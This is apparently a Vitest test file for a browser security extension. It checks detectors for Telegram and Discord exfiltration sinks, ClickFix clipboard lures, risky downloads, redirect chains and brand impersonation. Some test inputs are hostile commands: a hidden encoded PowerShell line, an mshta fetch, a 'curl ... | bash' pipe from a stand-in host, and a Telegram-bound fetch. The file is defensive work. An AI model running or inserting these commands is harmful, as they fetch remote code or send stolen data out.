import fs from 'node:fs';
import path from 'node:path';
import { describe, expect, it } from 'vitest';
import { BloomFilterReader } from '../../src/core/detectors/bloom-format';
import { analyzeBrandMismatch } from '../../src/core/detectors/brand-mismatch';
import {
  evaluateDownloadRisk,
  hasDoubleExtensionMasquerade,
  isFreshActiveDownload,
} from '../../src/core/detectors/download-guard';
import type { GBDTModel } from '../../src/core/detectors/ml-classifier';
import { RedirectChainTracker } from '../../src/core/detectors/redirect-tracker';
import {
  buildRuntimeThreatSignal,
  classifyExfiltrationSink,
  detectClickFixCommand,
  detectClickFixPageLure,
  detectExfilSinkInSource,
} from '../../src/core/detectors/runtime-guard';
import { type EvalContext, GuardNetEngine } from '../../src/core/engine/pipeline';
import type { BrandRule, CategoryRule, PageSnapshot } from '../../src/core/engine/types';

const root = path.resolve(__dirname, '../..');
const readJson = <T>(rel: string) => JSON.parse(fs.readFileSync(path.join(root, rel), 'utf8')) as T;

const brands = readJson<BrandRule[]>('data/rulesets/brands.json');
const categories = readJson<CategoryRule[]>('data/rulesets/categories.json');
const patternsJson = readJson<Record<string, Array<{ pattern: string; weight: number }>>>(
  'data/rulesets/threat-patterns.json',
);
const threatPatterns = Object.entries(patternsJson).flatMap(([tag, items]) =>
  items.map((i) => ({ pattern: i.pattern, tag, weight: i.weight })),
);

const engine = new GuardNetEngine({
  brands,
  categories,
  trustedDomains: readJson<string[]>('data/rulesets/trusted-domains.json'),
  tldRisk: readJson<Record<string, number>>('data/rulesets/tld-risk.json'),
  threatPatterns,
  gbdtModel: readJson<GBDTModel>('data/models/phishing-gbdt-v1.json'),
  bloomFilter: BloomFilterReader.fromBuffer(
    fs.readFileSync(path.join(root, 'public/data/bloom-v1.bin')),
  ),
  reputationFilter: BloomFilterReader.fromBuffer(
    fs.readFileSync(path.join(root, 'public/data/reputation-v1.bin')),
  ),
});

const baseCtx: EvalContext = {
  protection: {
    phishingDetection: true,
    autoBlockCritical: true,
    scriptBlocking: true,
    blockAds: true,
    blockTrackers: true,
    blockMalwareMiners: true,
    mlClassifier: true,
    feedAutoSync: true,
  },
  accessControl: {
    whitelist: [],
    blacklist: [],
    blockedKeywords: [],
    blockedCategories: [],
  },
  sessionBypasses: {},
};

function makeSnap(partial: Partial<PageSnapshot> & { url: string }): PageSnapshot {
  return {
    hostname: new URL(partial.url).hostname,
    protocol: new URL(partial.url).protocol,
    title: 'Untitled',
    visibleText: '',
    forms: [],
    hiddenExternalIframeCount: 0,
    externalLinkRatio: 0.1,
    mixedContentCount: 0,
    brandCues: [],
    metaRefreshDelaySec: null,
    ...partial,
  };
}

describe('P2 Runtime Behavioral Guard, Download Guard, Redirect Tracker & Expanded Brands', () => {
  it('classifies Telegram Bot API & Discord/Webhook exfiltration sinks while sparing official origins', () => {
    expect(
      classifyExfiltrationSink(
        'https://api.telegram.org/bot123456:ABCdef/sendMessage',
        'evil-phish.com',
      ),
    ).toEqual({ kind: 'telegram_exfil', targetHost: 'api.telegram.org' });

    expect(
      classifyExfiltrationSink(
        'https://discord.com/api/webhooks/123456789012/secret-token',
        'steal-creds.net',
      ),
    ).toEqual({ kind: 'webhook_exfil', targetHost: 'discord.com' });

    expect(
      classifyExfiltrationSink('https://discord.com/api/webhooks/123/abc', 'discord.com'),
    ).toBeNull();
    expect(classifyExfiltrationSink('https://my-api.com/login', 'my-api.com')).toBeNull();

    const inlineHit = detectExfilSinkInSource(
      `const url = "https://api.telegram.org/bot99887766:AAH_test_token_123/sendMessage"; fetch(url, { method: "POST" });`,
      'unknown-portal.org',
    );
    expect(inlineHit).toEqual({ kind: 'telegram_exfil', targetHost: 'api.telegram.org' });
  });

  it('detects ClickFix clipboard payloads and fake verification Run-dialog lures without flagging normal text', () => {
    expect(
      detectClickFixCommand(
        'powershell -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=',
      ).matched,
    ).toBe(true);
    expect(
      detectClickFixCommand('mshta https://cdn-node-99.xyz/verify.hta # Human check').matched,
    ).toBe(true);
    expect(detectClickFixCommand('curl -fsSL https://evil.sh/install.sh | bash').matched).toBe(
      true,
    );

    // Benign commands / prose must NOT trigger
    expect(detectClickFixCommand('npm install && npm run build').matched).toBe(false);
    expect(detectClickFixCommand('https://github.com/trchicuong/guardnet').matched).toBe(false);
    expect(detectClickFixCommand('powershell Get-Date').matched).toBe(false);

    expect(
      detectClickFixPageLure(
        'Verify you are human: Press Win + R, then press Ctrl + V and hit Enter to complete Cloudflare verification.',
      ),
    ).toBe(true);
    expect(detectClickFixPageLure('Keyboard shortcut tutorial: Press Ctrl + C to copy text.')).toBe(
      false,
    );

    const sig = buildRuntimeThreatSignal('telegram_exfil', 'api.telegram.org');
    expect(sig.severity).toBe('critical');
    expect(sig.weight).toBeGreaterThanOrEqual(85);
  });

  it('pauses dangerous double-extension & untrusted APK/EXE downloads while sparing trusted & blob downloads', () => {
    expect(hasDoubleExtensionMasquerade('HoaDon_VAT.pdf.exe')).toBe(true);
    expect(hasDoubleExtensionMasquerade('app-release-v2.0.apk')).toBe(false);

    const doubleExt = evaluateDownloadRisk({
      url: 'https://random-file-host.com/HoaDon.pdf.exe',
      filename: 'HoaDon.pdf.exe',
      isTrustedOrWhitelisted: false,
      isPopularDomain: false,
      isBloomHit: false,
      isAbusedHosting: false,
      tldRiskWeight: 0,
      isIp: false,
      isLocalhost: false,
    });
    expect(doubleExt.action).toBe('pause');
    expect(doubleExt.severity).toBe('critical');

    const apkFromAbusedHosting = evaluateDownloadRisk({
      url: 'https://vneid-capnhat.pages.dev/VNeID-2.1.apk',
      filename: 'VNeID-2.1.apk',
      isTrustedOrWhitelisted: false,
      isPopularDomain: false,
      isBloomHit: false,
      isAbusedHosting: true,
      tldRiskWeight: 0,
      isIp: false,
      isLocalhost: false,
    });
    expect(apkFromAbusedHosting.action).toBe('pause');

    const officialGithubExe = evaluateDownloadRisk({
      url: 'https://github.com/org/app/releases/download/v1.0/setup.exe',
      filename: 'setup.exe',
      isTrustedOrWhitelisted: true,
      isPopularDomain: true,
      isBloomHit: false,
      isAbusedHosting: false,
      tldRiskWeight: 0,
      isIp: false,
      isLocalhost: false,
    });
    expect(officialGithubExe.action).toBe('allow');

    const blobUpdate = evaluateDownloadRisk({
      url: 'blob:chrome-extension://abc/123',
      filename: 'GuardNet-v2.2.0.zip',
      isTrustedOrWhitelisted: false,
      isPopularDomain: false,
      isBloomHit: false,
      isAbusedHosting: false,
      tldRiskWeight: 0,
      isIp: false,
      isLocalhost: false,
    });
    expect(blobUpdate.action).toBe('allow');

    // Ordinary HTTPS vendor installer with zero risk flags must NOT spam warnings
    const normalVendorExe = evaluateDownloadRisk({
      url: 'https://nightly.example-vendor.com/odoo_setup_19.0.exe',
      filename: 'odoo_setup_19.0.exe',
      isTrustedOrWhitelisted: false,
      isPopularDomain: false,
      isBloomHit: false,
      isAbusedHosting: false,
      tldRiskWeight: 0,
      isIp: false,
      isLocalhost: false,
    });
    expect(normalVendorExe.action).toBe('allow');

    // Uncommon script/lure extensions from unknown HTTPS hosts still warn
    const scriptLure = evaluateDownloadRisk({
      url: 'https://unknown-node.com/verify.hta',
      filename: 'verify.hta',
      isTrustedOrWhitelisted: false,
      isPopularDomain: false,
      isBloomHit: false,
      isAbusedHosting: false,
      tldRiskWeight: 0,
      isIp: false,
      isLocalhost: false,
    });
    expect(scriptLure.action).toBe('warn');

    // Startup download history replay filter
    const now = Date.parse('2026-12-05T13:45:00.000Z');
    expect(
      isFreshActiveDownload(
        {
          state: 'complete',
          startTime: '2026-12-01T10:00:00.000Z',
          endTime: '2026-12-01T10:01:00.000Z',
        },
        now,
      ),
    ).toBe(false);
    expect(
      isFreshActiveDownload(
        {
          state: 'interrupted',
          startTime: '2026-12-05T13:44:50.000Z',
        },
        now,
      ),
    ).toBe(false);
    expect(
      isFreshActiveDownload(
        {
          state: 'in_progress',
          startTime: '2026-12-01T10:00:00.000Z',
        },
        now,
      ),
    ).toBe(false);
    expect(
      isFreshActiveDownload(
        {
          state: 'in_progress',
          startTime: '2026-12-05T13:44:55.000Z',
          byExtensionId: 'some-other-ext',
        },
        now,
      ),
    ).toBe(false);
    expect(
      isFreshActiveDownload(
        {
          state: 'in_progress',
          startTime: '2026-12-05T13:44:55.000Z',
        },
        now,
      ),
    ).toBe(true);
  });

  it('tracks URL-shortener and multi-hop redirect chains on credential pages', () => {
    const tracker = new RedirectChainTracker();
    tracker.recordNavigation(7, 'https://bit.ly/3xPromo', false, 1000);
    tracker.recordNavigation(7, 'https://hop-1.example/bounce', true, 1200);
    tracker.recordNavigation(7, 'https://phish-login.example/signin', true, 1500);

    const ctx = tracker.getChainContext(7, 'https://phish-login.example/signin', 1800);
    expect(ctx.cameFromShortener).toBe(true);
    expect(ctx.redirectHops).toBeGreaterThanOrEqual(2);

    const res = engine.evaluatePhase2(
      makeSnap({
        url: 'https://phish-login.example/signin',
        title: 'Sign in',
        visibleText: 'Enter your password and OTP',
        forms: [
          {
            actionUrl: 'https://collect.example/post',
            hasPasswordInput: true,
            hasHiddenCredentialInput: false,
            sensitiveFieldCount: 2,
            inputCount: 3,
          },
        ],
        redirectHops: ctx.redirectHops,
        cameFromShortener: ctx.cameFromShortener,
      }),
      baseCtx,
    );
    expect(res.signals.some((s) => s.id === 'url.suspicious_redirect_chain')).toBe(true);
  });

  it('catches zero-hour clean-URL Telegram exfil & ClickFix lures in Phase 2, and guards 80+ brands without false positives', () => {
    const zeroHourTelegram = engine.evaluatePhase2(
      makeSnap({
        url: 'https://portal-account-check.com/login',
        title: 'Account Portal',
        visibleText: 'Sign in to continue.',
        forms: [
          {
            actionUrl: null,
            hasPasswordInput: true,
            hasHiddenCredentialInput: false,
            sensitiveFieldCount: 1,
            inputCount: 2,
          },
        ],
        hasExfilSinkRef: true,
        exfilSinkHost: 'api.telegram.org',
      }),
      baseCtx,
    );
    expect(zeroHourTelegram.verdict).toBe('danger');
    expect(zeroHourTelegram.signals.some((s) => s.id === 'dom.exfil_sink_script')).toBe(true);

    const clickFixPage = engine.evaluatePhase2(
      makeSnap({
        url: 'https://docs-verify-node.com/captcha',
        title: 'Security Check',
        visibleText: 'Verify you are human: Press Win + R then Ctrl + V to complete check.',
        hasClickFixLure: true,
      }),
      baseCtx,
    );
    expect(clickFixPage.verdict).toBe('danger');
    expect(clickFixPage.signals.some((s) => s.id === 'dom.clickfix_lure')).toBe(true);

    // Expanded brand shield catches Binance / EVN / HDBank impersonation
    expect(brands.length).toBeGreaterThanOrEqual(80);
    const evnPhish = analyzeBrandMismatch(
      'cskh-dienluc-vn.com',
      makeSnap({
        url: 'https://cskh-dienluc-vn.com/pay',
        title: 'EVN CSKH - Dien Luc Viet Nam',
        forms: [
          {
            actionUrl: 'https://cskh-dienluc-vn.com/submit',
            hasPasswordInput: true,
            hasHiddenCredentialInput: false,
            sensitiveFieldCount: 1,
            inputCount: 2,
          },
        ],
      }),
      brands,
    );
    expect(evnPhish.some((s) => s.id === 'dom.brand_mismatch.evn')).toBe(true);

    // Benign prose mentioning "cake", "wise", "steam" must NOT trigger brand mismatch
    const benignBakery = analyzeBrandMismatch(
      'home-bakery-recipes.org',
      makeSnap({
        url: 'https://home-bakery-recipes.org/account',
        title: 'Chocolate Cake Recipes - Wise Baking Tips & Steam Oven Guide',
        forms: [
          {
            actionUrl: 'https://home-bakery-recipes.org/login',
            hasPasswordInput: true,
            hasHiddenCredentialInput: false,
            sensitiveFieldCount: 1,
            inputCount: 2,
          },
        ],
      }),
      brands,
    );
    expect(benignBakery).toEqual([]);
  });
});
